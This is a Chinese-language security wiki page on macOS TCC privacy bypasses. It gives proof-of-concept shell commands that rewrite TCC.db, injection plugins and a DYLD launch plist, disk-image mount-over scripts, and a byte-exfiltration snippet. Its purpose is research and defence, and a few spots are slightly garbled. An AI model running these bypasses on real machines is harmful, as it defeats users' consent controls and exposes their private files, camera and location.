# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>macOS TCC 绕过

{{#include ../../../../../banners/hacktricks-training.md}}

有关 TCC 授权存储以及自动化发送方/目标归属的信息，请参阅 [macOS TCC 概览](../index.html#identify-apple-events-sender-and-target-grants)。

## <span class="translation-source-anchor" id="by-functionality"></span>按功能分类

### <span class="translation-source-anchor" id="write-bypass"></span>写入绕过

这并不是一种绕过，只是 TCC 的工作方式：**它无法防止写入**。如果终端**无法读取用户的桌面，它仍然可以向其中写入**：

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

新的**文件**会被添加**扩展属性 `com.apple.macl`**，从而让**创建该文件的应用**能够读取它。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>TCC 点击劫持

可以**在 TCC 提示窗口上方放置另一个窗口**，让用户在毫无察觉的情况下**接受**提示。你可以在 [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking)中找到概念验证。<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>通过任意名称发起 TCC 请求

攻击者可以在 **`Info.plist`** 中**创建任意名称的应用**（例如 Finder、Google Chrome……），并让它请求访问受 TCC 保护的位置。用户会以为是正版应用在请求访问权限。\
此外，还可以**将正版应用从 Dock 中移除，并把伪造应用放进去**；这样，用户点击伪造应用（它可以使用相同的图标）时，伪造应用就能调用正版应用、请求 TCC 权限并执行恶意软件， 让用户误以为是正版应用请求了访问权限。<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

更多信息和概念验证：


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>SSH 绕过

默认情况下，通过 **SSH 访问曾拥有“完全磁盘访问权限”**。要禁用此权限，需要将其列出但设为禁用（从列表中移除并不能撤销这些权限）：<sup>[[2]](#references)</sup>

![通过任意名称发起 TCC 请求 - SSH 绕过：默认情况下，通过 SSH 访问曾拥有“完全磁盘访问权限”。要禁用此权限，需要将其列出但设为禁用（从列表中移除……](<../../../../../images/image (1077).png>)

你可以在此处查看一些**恶意软件绕过此保护的案例**：

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> 请注意，现在要启用 SSH，必须先授予**完全磁盘访问权限**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>处理扩展名 - CVE-2022-26767

文件会被赋予属性 **`com.apple.macl`**，以授予**特定应用读取该文件的权限。** 将文件**拖放\&** 到应用上时会设置此属性， 或者用户**连按两下**文件，以使用**默认应用**打开它时也会设置。

因此，用户可以**注册一个恶意应用**来处理所有扩展名，并调用 Launch Services **打开**任意文件（这样恶意应用就会获得读取该文件的权限）。<sup>[[23]](#references)</sup>

### iCloud

通过此授权项 **`com.apple.private.icloud-account-access`**，可以与 **`com.apple.iCloudHelper`** XPC 服务通信，该服务将**提供 iCloud 令牌**。

**iMovie** 和 **Garageband** 曾拥有此授权项，以及其他允许相关操作的授权项。

有关利用该授权项**获取 iCloud 令牌**的漏洞的更多**信息**，请查看演讲：[**#OBTS v5.0：“What Happens on your Mac, Stays on Apple's iCloud?!” - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>通过 Darwin 通知名称泄露 Spotlight 导入器中的数据

Spotlight 导入器可以读取 Spotlight 传递给其 `GetMetadataForFile` 回调的文件，即使没有“完全磁盘访问”权限的普通进程无法读取该文件。与[向已获 TCC 授权的进程注入代码](../macos-tcc-credential-and-data-theft.md)不同，这种方式需要先在本地取得立足点，以便安装导入器，并等待匹配的 Spotlight 索引事件。导入器受沙盒限制，但仅包含名称的 Darwin 通知可以将字节传递给沙盒外的监听器。这是一个数据泄露通道，并非从导入器获取 root 权限或任意文件访问能力的途径。<sup>[[24]](#references)</sup>

在导入器的 `Info.plist` 中，于 `CFBundleDocumentTypes` → `LSItemContentTypes` 下声明目标文件类型，然后将 bundle 安装到 `~/Library/Spotlight/` 或应用的 `Contents/Library/Spotlight/` 中。使用 `mdimport -L` 检查注册情况。[Spotlight 导入器一节](../../../../macos-auto-start-locations.md#spotlight-plugins)介绍了 bundle 的放置位置和文件类型匹配。导入器只会接收 Spotlight 选择交由它处理的文件；通常已有的导入器会优先处理。在 macOS 26 Tahoe 上，报告的测试中 `mdimport -i` 无法可靠地强制立即递归索引，而 `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` 会请求重新导入该导入器声明支持的 UTI。<sup>[[24]](#references)</sup>

要测试该通道，请在沙盒外使用 `notifyutil -w TEST_TEST_TEST` 启动监听器，然后使用 `CFNotificationCenterGetDarwinNotifyCenter()`，并将对象和 `userInfo` 设为 `NULL`，发布通知。与带有 `userInfo` 负载的分布式通知不同，Darwin 通知只有名称。对于二进制数据，使用 `notify_register_dispatch` 为十进制名称 `0` 到 `255` 注册外部监听器；将每个回调的注册项映射到其字节值。在 `GetMetadataForFile` 中，只读取 Spotlight 提供的 `pathToFile`，并将每个字节作为十进制通知名称发送：<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

监听器会重建字节序列，而不是自行读取受 TCC 保护的文件。已发布的 PoC 在 macOS 26 上、SIP 已启用的情况下，从一个没有完全磁盘访问权限的终端中恢复了 `knowledgeC.db` 的前 64 个字节。这是低带宽通道，不适合可靠地批量复制数据：Spotlight 可能不会索引或重新索引目标文件，而且多个导入器实例并发运行时，通知流可能交错。其他沙盒边界机制请参阅 [macOS 沙盒调试与绕过](../../macos-sandbox/macos-sandbox-debug-and-bypass/)。<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / 自动化

拥有 **`kTCCServiceAppleEvents`** 权限的应用可以**控制其他应用**。这意味着它可能会**滥用授予其他应用的权限**。<sup>[[2]](#references)</sup>

有关 AppleScript 的更多信息，请查看：


{{#ref}}
macos-apple-scripts.md
{{#endref}}

例如，如果某个应用对 **`iTerm` 拥有自动化权限**，比如在这个例子中，**`Terminal`** 可以访问 iTerm：

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>对 iTerm 的访问权限

没有 FDA 权限的 Terminal 可以调用拥有该权限的 iTerm，并借此执行操作：

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>对 Finder 的访问权限

或者，如果某个 App 可以访问 Finder，它就能运行如下脚本：

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>通过 App 行为

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

用户空间中的 **tccd 守护进程**使用 **`HOME`** **环境**变量，从以下位置访问 TCC 用户数据库：**`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

根据[这篇 Stack Exchange 帖子](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)，并且由于 TCC 守护进程通过 `launchd` 在当前用户的域中运行， 因此可以**控制传递给它的所有环境变量**。<sup>[[19]](#references)</sup>\
因此，**攻击者可以在 `$HOME` 环境**变量中，通过 **`launchctl`** 将其指向一个**受控**的**目录**，然后**重启** **TCC**守护进程， 接着**直接修改 TCC 数据库**，为自己授予**所有可用的 TCC 权限**，而无需提示最终用户。<sup>[[1]](#references)</sup>\
概念验证：

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - 备忘录

备忘录可以访问受 TCC 保护的位置，但新建的备忘录会**存储在非受保护的位置**。因此，攻击者可以让备忘录将受保护的文件复制到一条备忘录中，然后从非受保护的位置访问生成的数据：

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - 转移映射

二进制文件 `/usr/libexec/lsd`使用库 `libsecurity_translocate`，并具有权限 `com.apple.private.nullfs_allow`，允许它创建 **nullfs** 挂载；此外，它还具有权限 `com.apple.private.tcc.allow` 以及 **`kTCCServiceSystemPolicyAllFiles`**，可用于访问所有文件。

可以给“Library”添加隔离属性，调用 **`com.apple.security.translocation`** XPC 服务，之后它会将 Library 映射到 **`$TMPDIR/AppTranslocation/d/d/Library`**，从而可以**访问** Library 中的所有文稿。

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - FileProvider 符号链接竞态

将文件操作交给**特权辅助程序**（此处为 **`fileproviderd`** / `Files.app`）的 App 会**代表用户**复制或移动项目，因此执行复制时使用的是辅助程序的权限，而非调用方的权限。

Jamf Threat Labs 展示了操作前执行的符号链接验证可能遭遇**竞态**：攻击者不是在**最后一个**路径组件（该组件会被检查）上植入符号链接， 而是在复制已经开始**之后**，替换路径中的**中间**目录。随后，特权辅助程序会跟随攻击者控制的链接，读取或写入受 TCC 保护的位置，**整个过程不会显示任何提示**。<sup>[[5]](#references)</sup>

路径中**没有**随机 UUID 保护的目录（例如 `~/Library/Mobile Documents/com~apple~CloudDocs`）是最容易攻击的目标，因为攻击者可以预测竞态所需的完整路径。

> [!TIP]
> 需要留意的通用模式是：**任何多次解析路径的特权进程**（先检查后使用，或`rename()`/`copyfile()`分别解析源路径和目标路径）都可能因路径中途的目录被替换而遭到竞速攻击。只有`O_NOFOLLOW_ANY`、针对已打开目录 FD 调用`openat()`，或`realpath()`后重新验证，才能真正关闭这个窗口。

更多信息请参阅[**Jamf Threat Labs 的分析**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)。<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3`可以通过启用`SQLITE_ENABLE_SQLLOG`进行构建，从而添加一个由环境变量驱动的日志钩子（[上游的`test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)）：<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – 对于**每个打开的数据库**，都会将**数据库文件的副本**和 SQL 语句日志写入`path`（该目录必须已存在）。
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – 每次打开或附加数据库时都**创建一个新副本**，而不是重复使用已有副本。
- **`SQLITE_SQLLOG_CONDITIONAL`** – 仅当主数据库旁边存在`<database>-sqllog`文件时，才记录连接日志。

如果你能将此变量注入拥有**FDA**权限且会打开 SQLite 数据库的进程，它就会欣然将**这些受保护的数据库复制**到你控制的目录中。由于目标文件名源自攻击者可控的数据，在目标位置预先放置**符号链接**，就能将同一种原语变成具有目标进程权限的**任意文件写入**。

### **SQLITE_AUTO_TRACE**

如果设置了环境变量 **`SQLITE_AUTO_TRACE`**，**`libsqlite3.dylib`** 库就会开始**记录**所有 SQL 查询。许多应用程序都使用了这个库，因此可以记录它们的所有 SQLite 查询。<sup>[[22]](#references)</sup>

有几个 Apple 应用程序使用这个库来访问受 TCC 保护的信息。

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>搜寻由环境变量驱动的文件写入

前面两个条目都是同一种通用技术的实例，值得继续寻找更多案例：**加载到具有 TCC 特权的应用中的框架，常常会暴露调试或日志环境变量，让进程在调用方指定的路径创建文件**。

查找流程：

1. 选定一个拥有 FDA 或其他高价值 TCC 权限的目标（`Music`、`TV`、`Terminal`、MDM 代理等），并列出它链接的框架（`otool -L`、`vmmap`）。
2. 在这些框架中搜索`getenv`字符串：`strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`。
3. 通过`launchctl setenv NAME /path/you/control`设置候选变量，启动应用，然后用`fs_usage -w -f filesys <pid>`或`sudo fs_usage | grep <path>`观察它在文件系统上的行为。
4. 如果进程在你的目录中**创建或重命名**文件，你就获得了一个写入原语：将目标位置指向符号链接（或像上面的 CVE-2024-44131 一样，竞速替换中间目录），即可将写入重定向到`~/Library/Application Support/com.apple.TCC/TCC.db`。

> [!TIP]
> 有两点限制。首先，对于强化运行时二进制文件，**`DYLD_*`变量会被忽略**，除非应用随附了 [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)授权（“一个布尔值，用于指明应用是否可能受到动态链接器环境变量的影响；你可以利用这些变量向应用进程注入代码”）——另请参阅 用于指示应用是否可能受到动态链接器环境变量的影响，你可以利用这些变量向应用进程注入代码”）——另见 [公证：强化运行时](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)。其次，Apple 会在框架调试变量被报告后逐一移除它们，因此某个变量在一个 macOS 版本中可用，到了下一个版本往往就不复存在了。如果设置某个变量后，应用程序悄无声息地拒绝启动，就将该变量视为已被过滤。<sup>[[7]](#references)[[8]](#references)</sup>

有关使用链接器变量实现同类技巧，请参阅[macOS Dyld 劫持与 DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md)。

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Apple 远程桌面

作为 root，你可以启用此服务，而**ARD 代理将拥有完整磁盘访问权限**，用户随后可能滥用这一点，让它复制新的**TCC 用户数据库**。

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>通过**NFSHomeDirectory**

TCC 使用用户 HOME 文件夹中的数据库来控制对该用户专属资源的访问，数据库位于 **$HOME/Library/Application Support/com.apple.TCC/TCC.db**。\
因此，如果用户设法在指向**不同文件夹**的 $HOME 环境变量下重启 TCC，就可以在 **/Library/Application Support/com.apple.TCC/TCC.db** 中创建新的 TCC 数据库，并诱使 TCC 向任意应用授予任意 TCC 权限。

> [!TIP]
> 请注意，Apple 使用用户个人资料中 **`NFSHomeDirectory`** 属性保存的设置作为 **`$HOME` 的值**，因此，如果你攻陷了有权限修改此值的应用（**`kTCCServiceSystemPolicySysAdminFiles`**）， 你可以借助 TCC 绕过来**武器化**此选项。

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - 目录实用工具](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

**第一个概念验证**使用[**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/)和 [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/)来修改用户的 **HOME** 文件夹。

1. 获取目标应用的 _csreq_ blob。
2. 放置一个伪造的 _TCC.db_ 文件，其中包含所需的访问权限和 _csreq_ blob。
3. 使用[**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/)导出用户的目录服务条目。
4. 修改目录服务条目，更改用户的主目录。
5. 使用[**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/)导入修改后的目录服务条目。
6. 停止用户的 _tccd_，然后重启该进程。

第二个概念验证使用了 **`/usr/libexec/configd`**，它具有值为 `kTCCServiceSystemPolicySysAdminFiles` 的 `com.apple.private.tcc.allow`。\
可以使用 **`-t`** 选项运行 **`configd`**，攻击者可以指定要加载的**自定义 Bundle**。因此，该漏洞利用**以……取代**了通过 **`dsexport`** 和 **`dsimport`** 更改用户 主目录的方法，改为注入 **`configd` 代码**。

如需了解更多信息，请查看[**原始报告**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)。<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>通过进程注入

有多种技术可以将代码注入进程并滥用其 TCC 权限：


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

此外，发现最常见的绕过 TCC 的进程注入方式是通过**插件（加载库）**。\
插件是额外的代码，通常以库或 plist 的形式存在，由**主应用程序加载**，并在其上下文中执行。因此，如果主应用程序能够访问受 TCC 限制的文件（通过已授予的权限或权利），那么**自定义代码也能访问这些文件**。

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - 目录实用工具

该应用程序`/System/Library/CoreServices/Applications/Directory Utility.app`具有权利 **`kTCCServiceSystemPolicySysAdminFiles`**，会加载扩展名为 **`.daplug`** 的插件，并且**未启用强化运行时**。

要利用此 CVE，需**更改** **`NFSHomeDirectory`**（滥用先前提到的权利），以**接管用户的 TCC 数据库**并绕过 TCC。

如需了解更多信息，请查看[**原始报告**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)。<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

二进制文件 **`/usr/sbin/coreaudiod`** 具有以下权利：`com.apple.security.cs.disable-library-validation`和`com.apple.private.tcc.manager`。前者**允许注入代码**，后者则赋予其**管理 TCC**的权限。

该二进制文件允许从文件夹`/Library/Audio/Plug-Ins/HAL`加载**第三方插件**。因此，可以使用此 PoC**加载插件并滥用 TCC 权限**：<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

如需了解更多信息，请查看[**原始报告**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)。<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>设备抽象层（DAL）插件

通过 Core Media I/O 打开摄像头视频流的系统应用程序（具有 **`kTCCServiceCamera`** 的应用程序），会在进程中加载位于`/Library/CoreMediaIO/Plug-Ins/DAL`中的**这些插件**（不受 SIP 限制）。

只需在其中存放一个带有常见**构造函数**的库，即可**注入代码**。

多个 Apple 应用程序都存在此漏洞。

### Firefox

Firefox 应用程序具有权利`com.apple.security.cs.disable-library-validation`和`com.apple.security.cs.allow-dyld-environment-variables`：<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

如需了解更多关于如何轻松利用此漏洞的信息，[**请查看原始报告**](https://wojciechregula.blog/post/how-to-rob-a-firefox/)。<sup>[[14]](#references)</sup>

### CVE-2020-10006

二进制文件`/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl`具有权利 **`com.apple.private.tcc.allow`** 和 **`com.apple.security.get-task-allow`**，因此可以向进程中注入代码并使用 TCC 权限。

### CVE-2023-26818 - Telegram

Telegram 拥有 **`com.apple.security.cs.allow-dyld-environment-variables`** 和 **`com.apple.security.cs.disable-library-validation`** 权限，因此可以利用它来**获取其权限**，例如使用摄像头录制。你可以[**在分析报告中找到载荷**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)。<sup>[[15]](#references)</sup>

请注意，若要使用环境变量加载库，需创建一个**自定义 plist** 来注入该库，并使用 **`launchctl`** 启动它：<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>通过调用 open

即使处于沙盒中，也可以调用 **`open`**

### <span class="translation-source-anchor" id="terminal-scripts"></span>终端脚本

至少在技术人员使用的电脑上，授予终端**完全磁盘访问权限 (FDA)** 的情况相当常见。也可以利用该权限调用 **`.terminal`** 脚本。

**`.terminal`** 脚本是 plist 文件，例如下面这个文件，其中 **`CommandString`** 键指定了要执行的命令：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

应用程序可以在 /tmp 等位置写入终端脚本，并通过如下命令启动它：

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>通过挂载

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC 绕过与权限提升

**任何用户**（即使没有特权）都可以创建并挂载 Time Machine 快照，进而**访问该快照中的所有文件**。\
所需的**唯一特权**是让所用的应用程序（如 `Terminal`）拥有**完全磁盘访问权限** (FDA)（`kTCCServiceSystemPolicyAllfiles`），而该权限必须由管理员授予。<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

更详细的说明[**请参阅原始报告**](https://theevilbit.github.io/posts/cve_2020_9771/)。<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 和 CVE-2021-30808 - 覆盖挂载 TCC 文件

即使 TCC 数据库文件受到保护，仍可以**在该目录上覆盖挂载**新的 TCC.db 文件：

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

请查看[**原始分析报告**](https://theevilbit.github.io/posts/cve-2021-30808/)中的**完整漏洞利用**。<sup>[[21]](#references)</sup>

### CVE-2024-40855

如[原始分析报告](https://www.kandji.io/blog/macos-audit-story-part2)所述，此 CVE 利用了 `diskarbitrationd`。<sup>[[16]](#references)</sup>

公共 `DiskArbitration` 框架中的函数 `DADiskMountWithArgumentsCommon` 执行安全检查。不过，可以通过直接调用 `diskarbitrationd` 绕过这些检查，因此能够在路径中使用 `../` 路径元素和符号链接。

由于 `diskarbitrationd` 拥有 `com.apple.private.security.storage-exempt.heritable` 权限，攻击者因此能够在任意位置执行挂载操作，包括覆盖 TCC 数据库。

### <span class="translation-source-anchor" id="asr"></span>自动语音识别

工具 **`/usr/sbin/asr`** 可以复制整个磁盘并将其挂载到其他位置，从而绕过 TCC 保护。

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - 定位服务

定位服务**不会**像其他服务那样存储在 TCC 数据库中。它们由 `locationd` 管理，该进程在以下位置维护自己的允许列表：**`/var/db/locationd/clients.plist`**：<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

每个条目都以客户端（程序包 ID 或可执行文件路径）为键，并包含 `Authorized`、`BundleId`、`Executable` 和 `Registered` 等字段。<sup>[[4]](#references)</sup>

`clients.plist` 文件本身受 Sandbox/TCC 保护，即使以 root 身份也无法编辑——但 **`/var/db/locationd/` 目录并未受到挂载保护**。因此，以 root 身份运行的攻击者可以创建一个包含其自有 `clients.plist` 的磁盘映像（并将其二进制文件标记为 `Authorized`），将其挂载到该目录上方，然后重启 `locationd`，使伪造的允许列表生效。<sup>[[3]](#references)</sup>

> [!TIP]
> 这与上文提到的 `hdiutil`/`mount` TCC 绕过手法如出一辙：受保护的是*文件*，而非*文件所在的目录*，所以只要替换整个目录，而不是文件即可。

## <span class="translation-source-anchor" id="by-startup-apps"></span>通过启动应用


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>通过 grep

在一些情况下，文件会在未受保护的位置存储电子邮件、电话号码、消息等敏感信息（这在 Apple 看来属于漏洞）。

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>合成点击

